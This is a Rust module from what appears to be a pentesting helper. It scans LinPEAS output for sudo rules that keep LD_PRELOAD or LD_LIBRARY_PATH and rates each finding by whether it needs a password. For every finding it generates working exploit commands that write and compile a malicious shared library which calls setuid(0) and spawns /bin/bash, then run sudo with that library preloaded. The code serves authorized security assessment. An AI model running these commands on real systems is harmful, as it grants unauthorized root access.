//! Detect LD_PRELOAD/LD_LIBRARY_PATH abuse via sudo env_keep from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;
use crate::util::first_token;

fn env_keep_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)env_keep\s*\+?=\s*"?(LD_(?:PRELOAD|LIBRARY_PATH))"?"#).unwrap()
    })
}

fn sudo_rule_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\([^)]+\)\s+(.+)").unwrap())
}

fn flag_prefix_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(?:[A-Za-z_]+\s*:\s*)+").unwrap())
}

fn parse_env_vars(section_text: &str) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    for line in section_text.lines() {
        for m in env_keep_re().captures_iter(line) {
            let var = m[1].to_uppercase();
            if !found.contains(&var) {
                found.push(var);
            }
        }
    }
    found
}

fn parse_first_sudo_command(section_text: &str) -> (Option<String>, bool) {
    let mut nopasswd_cmd: Option<String> = None;
    let mut any_cmd: Option<String> = None;

    for line in section_text.lines() {
        let Some(m) = sudo_rule_re().captures(line) else {
            continue;
        };
        let rest = m[1].trim();
        let is_nopasswd = rest.to_uppercase().contains("NOPASSWD");
        let cmd_part = flag_prefix_re().replace(rest, "").into_owned();
        let cmd_part = cmd_part.trim();
        let cmd = first_token(cmd_part);
        if cmd.is_empty() || cmd.to_uppercase() == "ALL" || !cmd.starts_with('/') {
            continue;
        }
        if is_nopasswd && nopasswd_cmd.is_none() {
            nopasswd_cmd = Some(cmd.to_string());
        }
        if any_cmd.is_none() {
            any_cmd = Some(cmd.to_string());
        }
    }

    if nopasswd_cmd.is_some() {
        (nopasswd_cmd, true)
    } else if any_cmd.is_some() {
        (any_cmd, false)
    } else {
        (None, false)
    }
}

pub fn generate_ld_preload_commands(sudo_command: &str) -> Vec<String> {
    vec![
        format!(
            "gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles && sudo LD_PRELOAD=/tmp/shell.so {sudo_command}"
        ),
        "echo '#include <stdio.h>' > /tmp/shell.c".to_string(),
        "echo '#include <sys/types.h>' >> /tmp/shell.c".to_string(),
        "echo '#include <stdlib.h>' >> /tmp/shell.c".to_string(),
        "echo 'void _init() { unsetenv(\"LD_PRELOAD\"); setgid(0); setuid(0); system(\"/bin/bash\"); }' >> /tmp/shell.c"
            .to_string(),
        "gcc -fPIC -shared -nostartfiles -o /tmp/shell.so /tmp/shell.c".to_string(),
        format!("sudo LD_PRELOAD=/tmp/shell.so {sudo_command}"),
    ]
}

pub fn generate_ld_library_path_commands(sudo_command: &str) -> Vec<String> {
    vec![
        format!(
            "gcc -o /tmp/libcrypt.so.1 -shared -fPIC /tmp/libcrypt.c && sudo LD_LIBRARY_PATH=/tmp {sudo_command}"
        ),
        "echo '#include <stdio.h>' > /tmp/libcrypt.c".to_string(),
        "echo '#include <stdlib.h>' >> /tmp/libcrypt.c".to_string(),
        "echo 'static void hijack() __attribute__((constructor));' >> /tmp/libcrypt.c".to_string(),
        "echo 'void hijack() { unsetenv(\"LD_LIBRARY_PATH\"); setuid(0); system(\"/bin/bash\"); }' >> /tmp/libcrypt.c"
            .to_string(),
        "gcc -o /tmp/libcrypt.so.1 -shared -fPIC /tmp/libcrypt.c".to_string(),
        format!("sudo LD_LIBRARY_PATH=/tmp {sudo_command}"),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    let env_vars = parse_env_vars(section_text);
    if env_vars.is_empty() {
        return Vec::new();
    }

    let (sudo_command, nopasswd) = parse_first_sudo_command(section_text);
    let Some(sudo_command) = sudo_command else {
        return Vec::new();
    };

    let severity = if nopasswd { "CRITICAL" } else { "HIGH" };
    let mut findings: Vec<Finding> = Vec::new();

    for var in env_vars {
        let commands = if var == "LD_PRELOAD" {
            generate_ld_preload_commands(&sudo_command)
        } else {
            generate_ld_library_path_commands(&sudo_command)
        };
        findings.push(Finding {
            env_var: Some(var),
            sudo_command: Some(sudo_command.clone()),
            severity: severity.to_string(),
            ftype: "ld_preload".to_string(),
            nopasswd: Some(nopasswd),
            commands,
            ..Default::default()
        });
    }

    findings
}
